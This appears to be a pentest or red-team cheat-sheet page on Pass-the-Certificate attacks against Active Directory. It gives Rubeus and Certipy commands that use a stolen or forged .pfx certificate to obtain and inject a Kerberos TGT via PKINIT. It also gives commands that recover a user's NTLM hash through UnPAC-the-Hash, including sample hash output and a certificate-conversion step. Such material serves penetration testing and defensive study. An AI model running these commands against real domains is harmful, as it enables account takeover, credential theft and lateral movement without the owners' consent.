# Pass-the-Certificate (PKINIT & UnPAC-the-Hash)

Authenticate to Active Directory using an X.509 certificate (`.pfx`) via **PKINIT** (Kerberos Public Key Cryptography for Initial Authentication) to obtain a TGT—and optionally recover the user's **NTLM hash** via **UnPAC-the-Hash**.

---

## Prerequisites
- Valid `.pfx` (or `.pem` + key) certificate with **Client Authentication** EKU (`1.3.6.1.5.5.7.3.2`) mapped to a target user/computer (e.g. from [AD CS](../ad-cs/README.md) or [Shadow Credentials](../acl-and-gpo/shadow-credentials.md)).
- AD CS / PKINIT enabled on Domain Controllers (default when AD CS is deployed).

---

## 1. Request TGT via Certificate

{% tabs %}
{% tab title="Windows (Rubeus)" %}
```cmd
# Authenticate with .pfx and inject TGT into current session
Rubeus.exe asktgt /user:<TARGET_USER> /certificate:C:\AD\Tools\cert.pfx /password:<PFX_PASS> /domain:<DOMAIN> /dc:<DC> /ptt

# Save to .kirbi file instead
Rubeus.exe asktgt /user:<TARGET_USER> /certificate:C:\AD\Tools\cert.pfx /password:<PFX_PASS> /outfile:C:\AD\Tools\loot\tgt.kirbi
```
{% endtab %}
{% tab title="Linux (Certipy)" %}
```bash
# Authenticates via PKINIT, saves .ccache, AND prints NTLM hash automatically
certipy auth -pfx cert.pfx -dc-ip <DC_IP>

export KRB5CCNAME=<TARGET_USER>.ccache
```
{% endtab %}
{% endtabs %}

---

## 2. UnPAC-the-Hash (Recover NT Hash from PKINIT)

Because PKINIT uses asymmetric keys, the KDC includes the user's NT hash encrypted inside the PAC's `PAC_CREDENTIAL_INFO` structure. Tools perform a U2U (User-to-User) TGS exchange to decrypt it, yielding the **NTLM hash** without touching LSASS.

{% tabs %}
{% tab title="Windows (Rubeus)" %}
```cmd
Rubeus.exe asktgt /user:<TARGET_USER> /certificate:C:\AD\Tools\cert.pfx /password:<PFX_PASS> /getcredentials /domain:<DOMAIN> /dc:<DC> /show
```
{% endtab %}
{% tab title="Linux (Certipy)" %}
```bash
certipy auth -pfx cert.pfx -dc-ip <DC_IP>
# Output: [*] Got hash for '<TARGET_USER>@<DOMAIN>': aad3b435b51404eeaad3b435b51404ee:<NTLM_HASH>
```
{% endtab %}
{% endtabs %}

{% hint style="info" %}
If you have separate `cert.pem` and `key.pem`, convert to `.pfx`:
`openssl pkcs12 -in cert.pem -inkey key.pem -keyex -CSP "Microsoft Enhanced Cryptographic Provider v1.0" -export -out cert.pfx`
{% endhint %}

